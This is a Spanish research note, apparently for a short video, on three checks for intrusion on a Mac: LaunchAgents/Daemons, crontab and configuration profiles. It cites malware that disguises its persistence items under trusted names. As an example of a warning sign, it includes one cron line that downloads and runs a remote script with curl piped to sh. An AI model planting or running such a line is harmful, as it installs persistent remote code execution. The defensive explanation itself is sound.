# Investigación: 3 señales de que alguien está dentro de tu Mac (2026-12-24)

Fuente de la noticia (solo como fuente, NO copiar su guion): reel IG DhTHUhjvbGL (46 s): 3 comandos de Terminal
(LaunchAgents, crontab, perfiles), pegar el resultado a Claude, CTA "WINDOWS".

## Datos comprobados
- LaunchAgents/LaunchDaemons: lo que arranca solo al iniciar sesión o el sistema. Carpetas: ~/Library/LaunchAgents,
  /Library/LaunchAgents, /Library/LaunchDaemons. Comando: `ls ~/Library/LaunchAgents /Library/LaunchAgents /Library/LaunchDaemons`.
  Es el método de persistencia más común en malware de Mac (SentinelOne, MITRE T1543.001): una LaunchAgent de usuario no
  necesita contraseña de administrador.
- Disfraces reales: AppleInsider (18-may-2026) informó de un infostealer que crea un `com.google.keystone.agent.plist`
  FALSO (mismo nombre que el actualizador real de Google) que se ejecuta cada 60 s. SOC Prime (abr-2026): stealer ligado a
  AMOS con LaunchAgent que se hace pasar por un componente de Spotlight. Moonlock (MacPaw): Atomic Stealer (AMOS) añadió
  una puerta trasera con un LaunchDaemon llamado `com.finder.helper` que sobrevive a reinicios y pide órdenes a su
  servidor cada 60 s; campañas en más de 120 países.
  → Un nombre que suena a Google, Apple o Finder no garantiza nada.
- `crontab -l`: tareas programadas del usuario. Lo normal en un Mac personal: "crontab: no crontab for <usuario>".
  Una línea tipo `*/5 * * * * curl -s <ip>/x.sh | sh` = cada 5 minutos descarga y ejecuta algo.
- `sudo profiles list`: perfiles de configuración (MDM). Lo normal en un Mac personal: "There are no configuration
  profiles installed". Un perfil puede cambiar ajustes, instalar certificados o permitir gestión remota. En un Mac de
  empresa es normal tener uno (el de la empresa). También visible en Ajustes del Sistema > General > Gestión de dispositivos.
- Ajustes del Sistema > General > Ítems de inicio (y "Permitir en segundo plano") muestra apps que arrancan solas, sin
  Terminal.
- Si sale algo raro: no borrar a lo loco; buscar el nombre, pegar el resultado a una IA (Claude) para que lo explique.

## Ideas de ángulo propio
- El reel original dice "nombre que no te suena = sospechoso". Giro propio y más útil: incluso un nombre que SÍ te suena
  puede ser falso (el keystone de Google falso, el com.finder.helper de AMOS).
- Mac de empresa: un perfil es normal ahí.
